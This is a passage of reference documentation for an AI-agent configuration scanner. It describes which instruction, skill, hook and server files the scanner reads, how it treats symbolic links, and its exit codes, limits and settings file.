mode; the connected registry gate does not judge them. Not read: source files outside a framework project; files below a `dist`, `build`, `out`, `.next`, `.nuxt`, `.svelte-kit`, `coverage`, `site-packages`, `node_modules`, `.venv`, `venv` or `__pycache__` directory, even when committed; `.pyi` and `.d.ts` files and `*.min.js`; imports by a computed name; the class behind a name re-exported through a module of the project or passed to a function that constructs it (a call of the name is named in the notice, never judged); other frameworks and forms (AutoGen, CrewAI, FastMCP's `Client`, the MCP SDK's `StdioServerParameters`, `load_mcp_tools`); configuration loaded at run time from a file (read only when its name is one of the configuration files above); and the frameworks' own approval settings (`require_approval`, `requireApproval`, `tool_filter`), so `SW-CFG-012` judges no server declared in code. Precision of the configuration rules on framework declarations has not been measured.

Read but not judged. Since 1.20.0 a scan reads more files than its rules judge in full, and says so here rather than with a notice, since nothing is left unread. In a hooks file, an entry without a command is not judged: `type` `prompt` (Cursor, Devin, Copilot), `http` (Copilot), `agent` and `mcp_tool` (Codex); it is part of the document's hash, so the lock sees a change to it. In `.codex/config.toml` only the servers and hooks are judged: the `[plugins]` and `[marketplaces]` entries are listed, not judged and not gated, and `developer_instructions`, `model_instructions_file`, the approval and sandbox keys, `[agents]` and profiles are not read; `notify` is not a hook in a project file, since Codex ignores it there. In `.gemini/settings.json`, `tools.discoveryCommand`, `tools.callCommand`, `mcp.serverCommand`, `tools.allowed` and `context.fileName` are not judged. In `.github/copilot/settings*.json` only the hooks, `enabledPlugins` and `extraKnownMarketplaces` are read: every other key is one Copilot ignores, and `permissions` is not judged. In `.devin/config*.json` only the hooks are read; the permissions are not judged. Commands, subagents, output styles and Copilot instruction files are judged by every skill rule except `SW-SKL-015` and `SW-SKL-031` over their text, and by `SW-SKL-036` over `allowed-tools` in the front matter of a file under a `commands` or `agents` folder. The other front matter keys are not judged for what they configure: inline `hooks` and `mcpServers` (a subagent's inline server is not a server item and is not gated), `permissionMode`, `tools`, `disallowedTools`, `model` and `skills`; a Copilot custom agent's `mcp-servers`, `hooks` and `handoffs`; a Gemini CLI agent file's `auth` values, which can run a command.

### Instruction files

Since 1.13.0 the scanner also finds the files that give instructions to a coding agent (the table above) and scans each one as an instruction file: every skill rule except the two about `SKILL.md` metadata, with Markdown rules reading a `.mdc`, `.cursorrules` or `.windsurfrules` file as Markdown. Paths match whatever their case (`claude.md`, `.Cursor/Rules/x.MDC`), as macOS and Windows open them and as configuration file names match, after `include`, `exclude` and the walk rules. A file inside a skill directory belongs to that skill and is scanned there, once, with a `.mdc`, `.cursorrules` or `.windsurfrules` file still read as Markdown; at most 300 instruction files are read per scan root, those an agent reads at the root of the repository first (root `AGENTS.md`, `CLAUDE.md`, `GEMINI.md` and their variants, the Copilot file, the root Cursor and Windsurf rules and, since 1.20.0, the files of the agent folders at the root: `.claude/`, `.cursor/agents/`, `.codex/agents/`, `.gemini/agents/`, `.devin/`, `.agents/agents/`, `.github/instructions/` and `.github/agents/`), then the rest shallowest first; more is the error `instructions_limit` and an incomplete scan (exit 2; see [Limits](#limits)). A symbolic link at one of these names is followed like one at a configuration file's name; one that cannot be followed is the notice `symlink_skipped`, wherever it points, even out of the scan root: an exception to the link rule of "What a scan reads", kept in 1.23.0. Since 1.30.1 a link to another link is the error `unsafe_path` instead, exit 2, unless `--follow-links` reads the chain: with the argument, a chain that stays inside the scan root and ends at a regular file within the instruction file and eight further links is read under the instruction file's path; a chain that leaves the scan root, loops, is longer, or ends at a directory or at a name the file set does not hold is the error with or without the argument, and its message says why `--follow-links` would not read it; a chain that ends at a file over 10 MiB is the error `unreadable`. The other links of the chain keep their own notice or error. A chain without the argument that ends at an instruction file the scan reads whole at its own path (`.github/copilot-instructions.md -> ../CLAUDE.md -> AGENTS.md`, one rule file shared between agents) leaves nothing unread: it stays the notice `symlink_skipped`, exit 0, as on 1.30.0, and so does a chain whose next link is itself an instruction file the scan reads (`CLAUDE.md -> AGENTS.md -> docs/ai.md`, read as `AGENTS.md`); a chain that ends inside a skill stays the error. Since 1.28.0 the command passes each instruction file's executable bit to the engine, as it passes a skill's: an executable instruction file whose first line names an interpreter (a shebang line) is read as a script (see [The rules](#the-rules)), and one whose content is not readable text gets SW-SKL-010, as on the hosted free scan; `scan --user` reads the bit of an instruction file of the home, except on Windows, which records none.

Each file is an item of kind `instructions` with a `format` (`agents-md`, `claude-md`, `gemini-md`, `copilot-instructions`, `cursor-mdc`, `cursorrules`, `windsurf-rules`, and since 1.20.0 `claude-rule`, `claude-command`, `claude-agent`, `claude-output-style`, `cursor-agent`, `codex-agent`, `gemini-agent`, `devin-agent`, `github-instructions` and `github-agent`; a `spellwarden scan --user` run also writes `codex-agents-md`, `devin-rules`, `codex-prompt` and `cursor-command`, see "Scanning a workstation") and a `front_matter`. The front matter of a Cursor rule (`description`, `globs`, `alwaysApply`), of a Windsurf or Devin rule (`trigger`, `globs`, `description`), of a Claude Code rule (`paths`, shown as `globs`), of a GitHub instruction file (`applyTo`, one string of comma-separated globs shown as `globs`, and `description`) and of a command, subagent or output style (`description`; one written as a YAML block, `|` or `>`, is not read and stays null) is read by a line parser, not YAML, because Cursor writes values YAML refuses (`globs: *.ts`); a block that cannot be read leaves `front_matter` null, still scans the file and gives the notice `instructions_front_matter`. The text and Markdown reports say when the agent applies a file next to its findings (`Applied: always`, `Applied to files matching: ...`, `Applied when the agent judges it relevant: ...` or `Applied when asked for`; since 1.20.0 a `global_rules.md` directly in a `.windsurf` or `.devin` folder is always applied, an output style when asked for, and a command, subagent or GitHub instruction file as its `globs` or `description` says), and SARIF results of an instruction file carry `properties.instructions` with the format and that scope. Each file is pinned in the lock file (`kind` `instructions`, with its `format` and the hash of its name and bytes) and uploaded in connected mode; the registry gate does not consider instruction files.

Since 1.20.0 commands, subagents and output styles are instruction files too: Markdown an agent takes as instructions. Each is an item of kind `instructions` with its format, counts toward the 300, is pinned in the lock file, uploaded in connected mode and left out with `instructions: false`. The commands and agents of a local plugin directory carry the plugin's name, and are never read before the root places; a command or agent file inside a skill directory belongs to that skill. Precision of the skill rules on command and subagent text has not been measured.

A linked directory in an instruction folder (`.claude/rules/shared -> ../../shared-rules`, as Claude Code documents for sharing rules) is not followed by default: it is the notice `symlink_skipped`, the rule files reached only through it are not judged, and the scan can pass with them unread. Since 1.20.0 `--follow-links` follows it. A link counts when a directory at its place could hold an instruction file by a folder rule (below `.claude/rules/`, `.cursor/rules/`, `.windsurf/rules/`, `.devin/rules/`, `.claude/commands/`, `.claude/agents/`, `.github/instructions/` or `.github/agents/`, a `<name>` folder in `.devin/agents/` or `.agents/agents/`, or the folder itself). When its target is a directory of the file set inside the scan root, each file below the target is offered under the link's path (`.claude/rules/shared/a.md`), the folder's own rule decides whether it is an instruction file there, and every output, the lock and the upload name it by that path. A link is followed one level: a link below the target is the error `unsafe_path` where its path would be an instruction file. A target that cannot be followed (absolute, through or to another link, missing, ignored by git, left out by `exclude`, written in another case, the scan root, or a directory that holds the link) is the error `unsafe_path` and an incomplete scan (exit 2): replace the link with the files it should hold, or leave it out with `exclude`. Since 1.30.0 (owner decision of 2026-12-02) a linked folder above an instruction folder (`.claude -> x` with `x/rules/a.md`, `.github`, `.agents` itself), through which a file below its target would be an instruction file it is not at its own path, is the error `unsafe_path` and an incomplete scan (exit 2) without the argument: replace the link with the files it should hold, follow it with `--follow-links`, or leave it out with `exclude` (up to 1.29.1 it was the notice `symlink_skipped`, with or without the argument, and those files were judged nowhere). With the argument it is followed like a linked instruction directory, and only the files that are instruction files through it and not at their own paths are read under its path. A link inside a local plugin directory is never followed so, and a link the 1.29.1 document check refuses stays that error. A target whose files gain an instruction reading only through a second link below it (`.claude -> x` with `x/rules -> ../y`) makes the link the same error; `--follow-links` reads nothing through the second link (a link is followed one level), so the scan stays incomplete with it too. The message names `--follow-links` only when following the link reads those files, and otherwise says why it would not: the target is reached through another link, is the scan root or holds the link, or the files lie behind a second link. A link above an instruction folder whose target is outside the scan root or absolute stays the notice `symlink_skipped`, with or without the argument. Never followed, with or without the argument: a link whose target is outside the scan root (without the argument the notice `symlink_skipped`; with it, since 1.23.0, the error `unsafe_path` and an incomplete scan, exit 2, with the same way out, where up to 1.22.0 it was a notice and what it leads to was not judged), a linked directory anywhere else, such as one that holds an `AGENTS.md` (the notice `symlink_skipped`; the files in them are judged where they really are), a link to a directory inside a skill or a local plugin directory (the error `unsafe_path`), and a configuration document, skill, plugin or agent card below a followed directory. Since 1.30.1 `--follow-links` also reads an instruction file that is a link to a link (see above). Give `spellwarden lock`, `lock --check`, `scan --locked` and the `baseline` commands the same `--follow-links` as `scan`: the lock does not record it, so a lock written with it is stale without it, and the other way round. `--staged --follow-links` reads the links and their targets as the index holds them. `scan --user` follows a link to a directory inside the home already and refuses `--follow-links`.

Instruction files are on by default. Set `instructions: false` in `.spellwarden/config.yml` to leave them out: they are then not found, locked, scanned or reported, and the report is the one 1.12.0 wrote, apart from the `tags` each finding carries since 1.13.0. Upgrading can change a result: a repository that holds instruction files can gain findings, so a gate that passed can fail, and a repository with a lock file sees its instruction files as `added` (lock `stale`, exit 3) until `spellwarden lock` is run once. A lock file that holds them is unreadable to 1.12.0 and older (`lock_unreadable`), and an older scanner refuses a config with the `instructions` key, so a team that runs two scanner versions against one repository must upgrade both or set `instructions: false`. Not read: `.github/prompts/*.prompt.md` (prompt files of VS Code's Local harness, which VS Code removes in February 2027); `.md` files in `.cursor/rules/` (Cursor ignores them); `.cursor/commands/` (no documented format); Windsurf and Devin workflows (`.windsurf/workflows/`, `.devin/workflows/`: they run only when the user asks, and the current agent does not support them); `.codex/agents/*.toml`; Gemini CLI's `.gemini/commands/**/*.toml`; and the files that need a parser or a rule the scanner does not have: `.cursor/permissions.json`, `.cursor/sandbox.json`, `.cursor/cli.json`, `.cursor/worktrees.json`, `.cursor/environment.json`, `.codex/rules/*.rules`, `.agents/plugins/marketplace.json`, Gemini CLI's policy files, `.claude/workflows/*.js`, a plugin's `.lsp.json` and `monitors/monitors.json`, the permissions of `.devin/config.json`, the approval keys of `.vscode/settings.json` and `copilot-setup-steps.yml`. The global rule files in a user's home directory are not part of a repository scan: `spellwarden scan --user` reads them (see "Scanning a workstation").

### Exit codes

| Code | Meaning |
|---|---|
| 0 | Passed: no unsuppressed finding at or above `--fail-on` (default `high`; `never` always passes on findings). |
| 1 | Failed on findings. |
| 2 | Incomplete or invalid (for `scan`, and since 1.16.2 for `lock` and `lock --check`, which then write and confirm no lock): a usage or settings error, an unreadable file (a file of agent content over 10 MiB among them), a configuration document or agent card the scanner refused or cut short (over 200 servers, 500 hooks or 200 plugins), a skill over 2000 files or 50 MiB, a symbolic link inside a skill or a local plugin directory whose target leaves the scan root (since 1.23.0), a front matter past its limits (since 1.19.0), a package the scan did not finish because `--time-limit` was reached (since 1.24.0), a framework source file that names a framework module in an import and does not parse, declares more than 200 servers or is over 10 MiB, or more framework source than 20,000 files or 256 MiB (since 1.31.0), with `--osv` or `--osv-db` a dependency manifest that does not parse or is over 10 MiB, over 50,000 entries in one, more than 1,000 manifests or 200,000 packages, or an `--osv-db` directory that holds no database (since 1.31.0), over 300 instruction files or 300 agent cards, or with `--follow-links` over 50 linked directories in instruction folders or a linked instruction folder whose target leaves the scan root (since 1.23.0), an invalid baseline entry, or a scanner crash; under `--user`, over 300 instruction files of one client or 1,000 skills in one skills directory, a link out of the home directory to files the scan reads, or to a directory inside a skill, a missing workstation credential or label, or a workstation upload that failed or was too large. |
| 3 | `--locked` (or `lock --check`) and the lock file is absent or out of date, everything having been read. |

When several apply, 2 wins over 1, and 1 over 3: an incomplete scan never looks like a pass. Every requested report is written before the exit.

`spellwarden guard` has exit codes of its own: the server's, or 2 when the guard did not start the server (see "`spellwarden guard`").

The notes of the description lint and the verdicts of the model-assisted analyzer (`--analyze`) never change the exit code: both are informational (see "Description lint" and "Model-assisted analyzer"). What a skill the analyzer could not read does to the exit code is in [Limits](#limits).

### Limits

The scanner has limits so that a run ends in bounded time and memory. One rule decides what happens when a limit is reached, and every limit follows it: **content the scanner leaves unread never looks like a pass.**

- **What the repository holds** (files, configuration documents, skills, instruction files, agent cards): the repository decides its size, so a limit reached is an error and the scan is incomplete (exit 2). The way out is a narrower scan with `exclude` in `.spellwarden/config.yml`, a change reviewers see in the diff, never a skip the scanner makes on its own. Where the scanner must choose what to read first, it reads what an agent loads first (for instruction files, the places at the repository root). Since 1.20.0 `--follow-links` follows at most 50 linked directories in instruction folders per scan root, those in the agent folders at the root first; more is the error `instructions_limit` (exit 2), and every file read through a link counts toward the 300 instruction files. A file over 10 MiB that is agent content is the error `unreadable` (since 1.16.1; it was a notice), and `exclude` is the way out (in connected mode a skill with an excluded file has no identity for the registry check, as for any file `exclude` leaves out of a skill); a file over 10 MiB that is no agent content is not read and is the notice `file_too_large`, since nothing an agent loads is left unjudged. Since 1.16.2 the same errors stop `spellwarden lock`, which writes no lock file (one already there is left as it was), and `lock --check`, which confirms nothing, both with exit 2 and each error printed with its way out: a lock written without the item would pass `--locked` while the item changed unseen (see [the lock file](#the-lock-file-spellwardenlockjson)). Since 1.22.0 the rules read a text file of a skill, and an instruction file, up to 10 MiB, the size up to which the command reads files; before, a text file over 1 MiB was read by no text rule, so the scan could pass. A library caller that hands the engine a larger text file gets the error `TextLimit`, never a result. A symbolic link inside a skill or a local plugin directory, or at a configuration path, that the scan does not follow is an error and the scan is incomplete, since 1.23.0 one whose target leaves the scan root too; an instruction file that is a link the scan cannot follow is the exception, a notice (see "What a scan reads"), except, since 1.30.1, one that is a link to another link, which is an error unless `--follow-links` reads the chain. The library's archive reader, which the hosted scan uses, bounds what it reads under a named directory at 2,000 files, 50 MiB unpacked and 10 MiB a file, and a whole archive at 100,000 entries and 50 MiB zipped for a repository read under a named directory (`REPOSITORY_LIMITS`, since 1.23.0), 20 MiB zipped otherwise; each bound reached is an error, never a pass. Since 1.31.0 the source files of a framework project are repository content too: one that names a framework module in an import and does not parse under the running Python, or in whose JavaScript or TypeScript tree-sitter cannot read a part that names a declaration class or lies inside a declaration, or a part beside a line that names one outside a declaration read whole, is the error `unreadable`, and so is one over 10 MiB or one whose values expand through names to more than 1,000,000 items (`a = [x, x]`, `b = [a, a]`, and so on); one that declares more than 200 servers is the error `truncated` (the first 200 are judged); more than 20,000 such files or 256 MiB of them in one scan is the error `framework_code_limit`. Each is an incomplete scan (exit 2) with `exclude` as the way out. A declaration value computed at run time is no limit: the file was read whole, and the notice `framework_declaration_computed` names the value, at most 50 notices per file and then one with the count left out, an output cap.
- **What a remote server sends to the probe** (tool, prompt and resource lists, a remote agent card): the server decides its size, and a limit reached there cannot fail your build, or any server could. It is shown in every report (`probe_list_incomplete`, the card's notice), and it never lowers a judgement: a tool list not read whole keeps SW-MCP-001 high. Since 1.16.1 the probe follows `nextCursor` as clients do, so a list split over pages is read whole: at most 10 pages of one list, 12 later-page requests per server on top of its first nine requests, and 200 entries per list, under the run's budget. A later page starts only while the probe's time so far, plus 10 seconds for that page and 10 for each first-page request it may still send, stays within 90 seconds, the longest a 1.16.0 probe could take (nine requests of at most 10 seconds), so a slow server cannot hold the run longer than before. A later page the run's budget refuses ends that list and never discards the probe or its findings. An entry identical to one already read in the list is read once, so a server that ignores the cursor and repeats a page gives each tool once; two different entries with the same name are both kept. A list is whole only when its last page named no further page; a repeated cursor or page, a cursor that is not a string, a page that cannot be read and any limit reached leave it read in part.
- **How long the scan reads** (the time limit, since 1.24.0): `--time-limit SECONDS` (default: no limit; there is no environment variable and no settings key, so a file in the repository cannot raise or remove it) limits the engine's reading of skills and instruction files, the one step whose time the repository decides, to SECONDS counted from the start of the scan, listing files and discovering items included; the configuration documents, the remote probes and agent-card fetches, the model-assisted analyzer, the baseline, the lock and the output have their own bounds, are not limited by it and still run. A skill or instruction file that the engine had not finished is the error `time_limit` and is not judged: a package is judged whole or not at all, and one that was not judged has no finding in the report. Every skill and instruction file after it is named by an error of its own, so nothing unread goes unnamed. The packages judged before the limit keep their findings, and the scan is incomplete (exit 2), so no gate passes on it. The way out is to split the content, leave a file out with `exclude` in `.spellwarden/config.yml`, or raise the limit. The limit is read at every file, every view and every rule and once for every 64 KiB of line text, so the scan stops within about the time one rule needs for one line of 10 MiB after it: at most 1.79 s past the limit on the machine of the 1.24.0 release run; the hosted step measured about twice this machine's time on a 50 MiB skill (257 s against 126.82 s), so a limit there leaves about twice that room. `scan --user` takes no limit. Since 1.31.0 the limit also covers the reading of framework source files (see [What a scan reads](#what-a-scan-reads)): it is read before each file and while a file's tree is walked (a parse itself is not stopped half way), and a file not read in time is the error `time_limit`, which names it and counts the files after it.
- **What the scanner writes** (the findings kept per package, the evidence of a finding): these cut output, not reading. Everything was judged, and the count of what was left out is shown (`findings_truncated`).

Since 1.31.0 the dependency lookup of `--osv` and `--osv-db` follows the same rule. What the repository holds: at most 1,000 manifests a scan, 50,000 entries a manifest and 200,000 distinct packages (`dependencies_limit`); a manifest that does not parse or is over 10 MiB (`unreadable`) and one not read before `--time-limit` (`time_limit`) are errors (exit 2), and `exclude` is the way out. What OSV.dev sends: at most 20 `querybatch` requests, 10 pages a query, 1,000 record fetches (a record read from `--osv-cache` is not counted), 30 seconds a request and 120 seconds in all, answers of 16 MiB and records of 4 MiB; a limit reached or a failure is the notice `osv_lookup_incomplete` (`osv_record_unread` for one record), `dependencies.complete` is false, and no package that was not looked up is shown as clean. The download of `spellwarden osv download`: 1 GiB, 30 minutes, 60 seconds without a byte, 2,000,000 entries, 16 MiB an entry and 8 GiB uncompressed; past one, the command exits 2 and keeps the old database. What the scanner writes: at most 500 SW-DEP findings (`findings_truncated` with the count), a summary of 200 characters and 20 aliases a finding. The age of the offline database is stated in every report (`osv_db_age`) and never changes the exit code.

Since 1.29.0 a symbolic link inside a skill or a local plugin directory that names a directory inside the scan root is the notice `symlink_skipped`, not an error, when the same scan reads every file under that directory whole, at its own path, as a member of the same package, and in every part the link's path would give it; the link's target text is then hashed into the package's lock item, so pointing it elsewhere makes the lock stale, and, since 1.30.1, the connected gate identifies the skill by the identity the hosted registry computes, with the link and the files behind it folded in (up to 1.30.0 such a skill was `unhashable`); the analyzer still treats it as a member link that was not followed. Every other case stays the error `unsafe_path` and an incomplete scan (exit 2):

| Case | Result |
|---|---|
| every file under the directory is read in the same package (`.claude/skills -> ../skills` in a repository that is its own plugin) | notice `symlink_skipped`; the exit code does not change; the lock records the link text |
| a target outside the scan root | error `unsafe_path`, exit 2 |
| a target the walk skipped or partly left out (`node_modules`, a skipped directory below it, an `exclude` match below it, a file over 10 MiB below it), the scan root, a directory that holds the link, a directory with files outside the package (a nested skill) | error `unsafe_path`, exit 2 |
| a link that would make a file below the directory a configuration document, a plugin's conventional document, an instruction file or an agent card it is not at its own path (`.claude -> agent-config`, `.claude/rules -> ../shared-rules`, `.well-known -> wk`) | error `unsafe_path`, exit 2 |
| a link that cannot be resolved (a missing target, a chain of links, a target that is not UTF-8, a link that cannot be read) | the error it was, exit 2 |

Since 1.29.1 such a member link is also the error `unsafe_path` when a file below the directory would be a plugin command or agent, or a skill file, only through the link (`plugins/x/commands -> shared`), and when a plugin manifest references a path through it (`"hooks": "./cfg/hooks.json"` with `cfg -> real`). A marketplace's local plugin source that is a symbolic link, or lies below one, is the error `unsafe_path` naming the link (its hooks were never read). A link to a directory that no skill or plugin holds is resolved through a chain of at most eight links and is the error `unsafe_path` when its target cannot be resolved inside the scan root, is reached through a link, names a listed path only in another case or Unicode form, lies in a skipped directory or an `exclude` match, or when a file at most two levels below it would be read through the link as a configuration document, a plugin document, a skill file or an agent card that it is not at its own path (`.claude -> agent-config` holding `settings.json`); any other such link stays the notice `symlink_skipped`. Known limits: a link whose target is outside the scan root, or is a submodule's own root, stays the notice. Since 1.30.0 a link above an instruction folder (`.claude -> x` with `x/rules/a.md`) is the error `unsafe_path` unless `--follow-links` reads it (see "Instruction files"); an archive of the hosted scan holding one has every directory link refused.

Since 1.19.0 the YAML front matter of a `SKILL.md`, and of a Markdown file in a skill's `commands/` or `agents/` directory, follows the rule for repository content (**SKILL.md front matter**): it is read only up to 64 KiB of text, 2,000 YAML nodes, a nesting depth of 32 and 50 aliases. A front matter past one of them is not read: the file is the error `unreadable`, naming the limit, the skill is not judged and the scan is incomplete (exit 2); it is never reported as a finding. The way out is to make the front matter smaller, or to leave the file out with `exclude` in `.spellwarden/config.yml`; `scan --user` reads no settings file, so there it is to make the front matter smaller or to remove a skill that is not used. Each limit is at least ten times the largest front matter among the repository's own fixtures (57 files measured for 1.19.0: at most 198 bytes, 11 nodes, a depth of 2 and no alias).

The probed tool hashes of 1.15.0 follow the rule for remote content. `lock --probe` does not pin a list with entries missing (more than 200 entries, a page not read, an entry without a name or address) and keeps the stored pin of a server it cannot read, with a warning; `scan --probe --locked` gives the notice `tools_not_compared` for a pinned server, or a list, it could not read or read with entries missing, and never makes the lock stale for it. The hashes cover each text as the probe keeps it (a description 1,000 characters, a title 256, a name 128, an address 2,048, 20 prompt arguments of 500 characters, the instructions 16,000 and a schema 16 KiB, above which a tool has no schema). A change past a cut is not seen. Since 1.16.1 a list whose entries were all read is pinned and compared even when the probe cut a text or dropped a schema in it, as the hosted product compares (1.15.0 and 1.16.0 left such a list out, so padding one description past 1,000 characters took a list out of the comparison): the hash over the texts as the probe keeps them changes when anything before a cut changes, `lock --probe` warns that the list is pinned as the probe keeps it, and `scan --probe --locked` gives the notice `probe_list_incomplete` naming it. Pins written by 1.15.0 and 1.16.0 compare as before. The probe result names such lists in `lists_cut`; the server's instructions cut at 16,000 characters count the same way. A schema nested deeper than 128 levels of objects and arrays is hashed as its JSON text, not as RFC 8785 JSON, so a change in it is still seen. The evidence of SW-MCP-012 shows at most 120 characters of each side. In the exports, the Docker MCP Gateway guard reads at most 1 MiB of a tool call or result and answers anything larger with an error result, and the ToolHive export matches the lower case, Capitalised and UPPER spellings of each verb only.

Since 1.31.0 `spellwarden guard` follows the same rule. A server's messages are content a remote party controls, so no limit there fails anything of yours, and every limit fails closed: a definition the guard cannot read, hash or compare is withheld, never passed. A line of the server longer than 16 MiB, or one that is not UTF-8 or not JSON, holds a duplicate key or a number JSON does not allow, or nests too deep, is dropped with a line in the client's log (a tool result longer than 16 MiB does not reach the client); more than 10,000 definitions in one array of a message withholds the whole array; a definition without its name or address is withheld. A line of the client has no limit: it is copied as bytes, never parsed. The lock file the guard reads is at most 10 MiB, a regular file and no link; past that, or when it cannot be read, the guard exits 2 without starting the server. The log shows at most 50 lines per message and 50 lines about dropped messages a session, then the count or a closing line. `spellwarden lock --approve` is the opposite case: a person approves all of what the server sends, so each of its limits (60 seconds a server, 100 pages a list, 10,000 definitions a kind) fails the approval and writes nothing; its output shows at most 2,000 characters of each definition, with the count not shown, and on a failure the server's last 20 lines of standard error, 1,000 characters each. A format 2 pin holds at most 10,000 definitions a kind; a lock that holds more is unreadable (exit 2).

`spellwarden scan --user` (see "Scanning a workstation") follows the same rule. What a home directory holds is the user's own content, so each of these limits reached is an error and an incomplete scan (exit 2), and the way out is to remove what is not used, or to scan without `--user`:

- at most 300 instruction files per client (`user_instructions_limit`), read in the order of the client table;
- at most 1,000 skills per skills directory (`user_skills_limit`);
- at most 200 plugins and 200 marketplaces per state file (`installed_plugins.json`, `known_marketplaces.json`, Codex's `config.toml`) and 200 Gemini CLI extensions (`truncated`), and since 1.20.0 200 plugin directories each of Codex (`$CODEX_HOME/plugins/cache/`), Copilot (`$COPILOT_HOME/installed-plugins/`) and Cursor (`~/.cursor/plugins/local/`) (`truncated`); each configuration document keeps the limits of a repository scan (1 MiB, 200 servers, 500 hooks, 200 plugins);
- files over 10 MiB (`unreadable`); Claude Code's `~/.claude.json`, which holds the client's own state, is read up to 10 MiB;
- a symbolic link to a place outside the home directory that leads to files the scan reads, and a link to a directory inside a skill (`unreadable`, one error per link, since 1.16.1; they were the notice `symlink_skipped`): they are not followed (spec decision D39), so what they lead to is not judged. Dotfile managers such as Nix home-manager make every client file such a link: those files are then not scanned, and the scan says so instead of reading as complete. A link out of the home is that error only when what the scan looks for below it exists below its target, checked without reading or listing anything there: for a link on a table path, the rest of that path (where the path has a `*`, the directory it would be matched in); for an entry of a skills directory, a `SKILL.md` in it; for an entry of Gemini CLI's extensions directory, a `gemini-extension.json` in it; inside a skill, the target itself. The way out: remove the link, or replace it with a copy of what it leads to; for a link on the base directory of a client (`~/.config`, `~/.claude`, `~/.codex`), the error also names the variable that moves that base (`XDG_CONFIG_HOME`, `CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `COPILOT_HOME`, `APPDATA`) when every row that reached the link starts there, since a base outside the home that such a variable names is read as it is: set it to the real path. A link out of the home that leads to nothing the scan reads, and a link whose target is missing or a loop, stay the notice `symlink_skipped`;
- the workstation upload: 1 MiB, 2,000 items and 1,000 findings, never cut (`workstation_upload_too_large`, nothing is sent). Its body lists at most 50 errors and 50 notices and carries their totals, and at most 8 roots per client with the client's number of roots in `roots_total` (since 1.16.2): output caps, since the report on the workstation lists them all, and each shows the count left out.

The description lint (since 1.17.0) lists at most 20 notes per skill in each report, an output cap: every description was checked, and the count left out is shown (`left_out` in the JSON report, "more notes were not kept" in the text report and "more notes are in the JSON report" in the Markdown report). Only overlap notes are ever left out; the three single-skill notes always fit.

A preset (since 1.18.0, see "Presets") is an output cap in this sense: a finding it turns off was judged and is counted in every report (the notice `preset`, the JSON report's `preset.off`), never silently dropped. It adds no limit, never leaves content unread and never hides an error.

The HTML report (since 1.18.0) has no size cap of its own: it holds every finding, notice and error of the JSON report, under the caps above (the findings kept per package, the evidence of a finding).

The model-assisted analyzer (`--analyze`, since 1.17.0) follows the same rule:

- what one skill sends is at most 120,000 bytes of masked UTF-8 text, SKILL.md and scripts together, all or nothing. A skill past it, or one whose SKILL.md or a script is not UTF-8 text, is not analysed: its `analysis` entry is `incomplete` with the `limit` (`too_large` with the bytes and the bound, or `not_text` with the file), the notice `analysis_incomplete` names the skill, and it is never shown as analysed or clean. The way out is to split the skill, or to raise the bound with `--analyze-max-bytes` (at most 10,000,000); for a file that is not text, make the file UTF-8 text, or move it out of the script selection (out of `scripts/`, without an executable mode and without a script extension). A skill with a SKILL.md or script the scan itself did not read (a file over 10 MiB, the error `unreadable`, or a member link that was not followed) is `incomplete` with `too_large` as well (its bytes are 10,485,760, the file limit, and since 1.19.0 its `limit` names that file in `path`), nothing is sent for it and nothing is cached; the way out is the file's own: make it smaller, leave it out of the skill, or replace the link with the file. Since 1.19.0 a SKILL.md or script the scan did not read for another reason (a path the git index holds only as an unresolved merge conflict under `--staged`, a file that cannot be read) is `incomplete` with `too_large` too, with that file in `path` and no `bytes`, since its size is not known, and the notice says that the file was not read; the way out is what the scan's error `unreadable` for that file says. Since 1.19.0 a skill with a front matter past a limit (see above), in its SKILL.md or in a Markdown file of its `commands/` or `agents/` directory, is the same: no rule judged the skill, so it is `incomplete` with `too_large`, that file in `path` and its real size in `bytes` (it was read, but not judged), nothing is sent for it, and a notice names the front matter; the description lint leaves such a skill out too. The analyzer is an extra you asked for, not the judgement of the rules, so only the analysis is incomplete: the scan's errors and its exit code stay as the rules left them;
- the model's answer is content a remote party controls: one over 1 MiB, off the schema or quoting a span that is not in the source is `not_analyzed` or `no_verdict` with its reason, and it never lowers a judgement; run the scan again;
- each request asks for an answer of at most a `max_tokens` of 4,096 tokens: the model's answer is content a remote party controls, and an answer cut there is not one whole JSON object, so it is `no_verdict` (`not_json`), never clean; the way out is to analyse again, or analyse a smaller skill, whose answer needs fewer tokens;
- each category keeps at most 5 spans, a summary of 300 characters and spans of 200: output caps, with the count of spans left out (`spans_left_out`); every span was checked before the cap.

### Settings: `.spellwarden/config.yml`

```yaml
version: 1
include: []                 # globs; empty means every file of the file set
exclude: ["tests/fixtures/**"]
fail-on: high
probe: false
telemetry: true
instructions: true           # instruction files; see "Instruction files"
preset: balanced             # strict, balanced or low-noise; see "Presets"
a2a:                          # agent cards; see "Checking A2A agent cards"
  cards: [deploy/agent/card.json]
  keys: .well-known/jwks.json
  agents: [https://agent.example.com/]
```

Since 1.31.0 the key `osv` (`true` or `false`) turns the online lookup of known vulnerabilities on; `SPELLWARDEN_OSV` and `--osv` or `--no-osv` win over it, and the offline database's directory is never a setting (`--osv-db`, `SPELLWARDEN_OSV_DB`). A scanner older than 1.31.0 refuses a file with `osv` (`settings_invalid`, unknown key), so a team that runs two scanner versions against one repository upgrades both before setting it.

The file is optional. An unknown key or a `version` other than 1 is an error (exit 2), so a typo never silently weakens a gate. A flag wins over the environment (`SPELLWARDEN_FAIL_ON`, `SPELLWARDEN_PROBE`, `SPELLWARDEN_TELEMETRY`, `SPELLWARDEN_PRESET`), which wins over the file. Private probing is deliberately not a setting (see "Probing"). The `preset` key (since 1.18.0: `strict`, `balanced` or `low-noise`) is described under "Presets"; on a pull or merge request it is read from the base revision with the rest of the file, so a request cannot lower its own checks. The `instructions` key (a boolean, default true) leaves the instruction files out when false; it has no flag and no environment variable, and on a pull or merge request it is read from the base revision with the rest of the file, so a request cannot switch off its own scanning. The `connected` mapping (`pack`, `upload`, `required`) is described under "Connected mode", the `a2a` mapping (`cards`, `keys`, `agents`) under "Checking A2A agent cards". On a pull or merge request `a2a.keys` and `a2a.agents` are read from the base revision even under `--config`, like `connected.pack` and `connected.required`: a request cannot choose the keys its cards are verified with or the agents that are fetched.

